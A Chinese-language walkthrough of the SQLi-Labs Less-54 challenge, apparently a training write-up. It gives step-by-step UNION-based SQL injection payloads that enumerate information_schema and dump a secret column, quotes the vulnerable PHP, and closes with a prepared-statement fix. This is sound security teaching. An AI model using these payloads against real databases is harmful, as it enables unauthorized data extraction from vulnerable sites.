# SQLi-Labs Less-54 Challenge-1 通关笔记

> 前 53 关都是"给你一个表，把数据拖出来"。
>
> **L54 开始是 Challenge：每关随机生成表名、列名、数据，还限制尝试次数。**
>
> 你要做的是：**找到随机表里的 secret key，提交它。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-54 (Challenge-1) |
| 地址 | `http://localhost/sqli-labs/Less-54/` |
| 参数 | GET `id` |
| 闭合 | `'` |
| 目标 | dump `challenges` 库随机表里的 **secret key** |
| 限制 | **10 次尝试**，超了重置 |

### 1.1 和前 53 关最大的区别

| | 前 53 关 | **L54** |
| --- | --- | --- |
| 表名 | 固定 `users` | **随机**（如 `wf2ar79so9`） |
| 列名 | 固定 `username/password` | **随机**（如 `secret_KZEP`） |
| 数据库 | `security` | **`challenges`** |
| 验证方式 | 看到数据就算过 | **必须提交 secret key** |
| 尝试次数 | 无限 | **10 次** |

**每重置一次，表名、列名、数据全变。**

---

## 二、后台代码（关键部分）

```php
$times = 10;
$table = table_name();          // 随机表名
$col   = column_name(1);        // 会话 id 列
$col1  = column_name(2);        // secret key 列

$sql = "SELECT * FROM security.users WHERE id='$id' LIMIT 0,1";
```

**注入点还是 `id`，闭合还是 `'`。**

**但你要查的表不在 `security`，在 `challenges`。**

---

## 三、我的解题步骤

### 步骤 1：确认数据库名

```
?id=-1' union select 1,database(),3 -- 
```

**返回：**

```
challenges
```

**注意：不是 `security`！**

### 步骤 2：查随机表名

```
?id=-1' union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
```

**我这次返回：**

```
wf2ar79so9
```

**每次重置都会变。**

### 步骤 3：查该表的列名

```
?id=-1' union select 1,group_concat(column_name),3
from information_schema.columns
where table_name='wf2ar79so9' and table_schema=database() -- 
```

**返回：**

```
id,sessid,secret_KZEP,tryy
```

**`secret_KZEP` 就是目标列。**

### 步骤 4：取出 secret

```
?id=-1' union select 1,secret_KZEP,3 from wf2ar79so9 -- 
```

**返回：**

```
I85RmdgPF5Xmsg1Ff1sPPzV7
```

### 步骤 5：提交

**页面底部有个表单：**

```
Submit Secret Key: [__________] [Submit]
```

**填入 secret，点 Submit。**

**成功时页面会出现：**

```html
<img src="../images/Less-54-1.jpg" />
```

**失败时是：**

```html
<img src="../images/slap1.jpg" />
```

**我实测提交后出现了 `Less-54-1.jpg` → 通关。**

---

## 四、原理分析

### 4.1 为什么数据库是 `challenges`

**代码里写的是 `SELECT * FROM security.users`（全限定表名）。**

**但连接默认库是 `challenges`，所以 `database()` 返回 `challenges`。**

**这是个细节——很多人先查 `database()` 看到 `challenges` 会愣一下。**

### 4.2 随机表名的意义

**它逼你"先查表名，再查数据"，不能直接 `from users`。**

**你必须走完整的四步：**

```
库名 → 表名 → 列名 → 数据
```

**这正是"盲打真实数据库"的流程。**

### 4.3 提交验证的逻辑

```php
$sql = "SELECT 1 FROM $table WHERE $col1 = '$key'";
$row = mysqli_fetch_array($result);

if($row){
    echo '<img src="../images/Less-54-1.jpg" />';   // 成功
    header("refresh:4; url=setup-db-challenge.php");  // 重置
}
```

**提交的内容会去数据库里比对。**

**对上了 → 成功图 + 4 秒后重置。**

---

## 五、踩坑

### 坑 1：以为数据库是 `security`

**这一关是 `challenges`。**

**用 `database()` 确认，别想当然。**

### 坑 2：直接 `from users`

**`challenges` 库里没有 `users` 表（或者不是你要的那张）。**

**必须先查表名。**

### 坑 3：列名写死 `secret`

**列名是 `secret_XXXX`，XXXX 是随机的。**

**要查 `information_schema.columns`。**

### 坑 4：尝试次数用光

**每次带 `?id=` 的请求都可能计入尝试。**

**10 次用完，挑战重置（表名、数据全变）。**

**所以要"一次查到关键信息"，别反复试错。**

### 坑 5：提交表单的字段名

**表单有两个字段：**

```html
<input type="text" name="key">
<input type="submit" name="answer_key" value="Submit">
```

**POST 时两个都要带，否则不触发验证逻辑。**

---

## 六、防御

**这一关是"综合练习"，没有特定的防御点。**

**回到通用的：**

```php
$stmt = $mysqli->prepare("SELECT * FROM security.users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

**外加：不要用"随机表名"当安全措施——它只是增加麻烦，不是防护。**

---

## 七、总结

| 步骤 | payload | 得到什么 |
| --- | --- | --- |
| 1 | `union select 1,database(),3` | `challenges` |
| 2 | `information_schema.tables` | `wf2ar79so9` |
| 3 | `information_schema.columns` | `secret_KZEP` |
| 4 | `from wf2ar79so9` | secret key |
| 5 | 提交 | `Less-54-1.jpg` |

**一句话**：

> **Challenge 关不考新知识，考的是"完整流程能不能一次走通"。**
>
> **库名 → 表名 → 列名 → 数据 → 提交，一步都不能少。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [MySQL: information_schema](https://dev.mysql.com/doc/refman/8.0/en/information-schema.html)
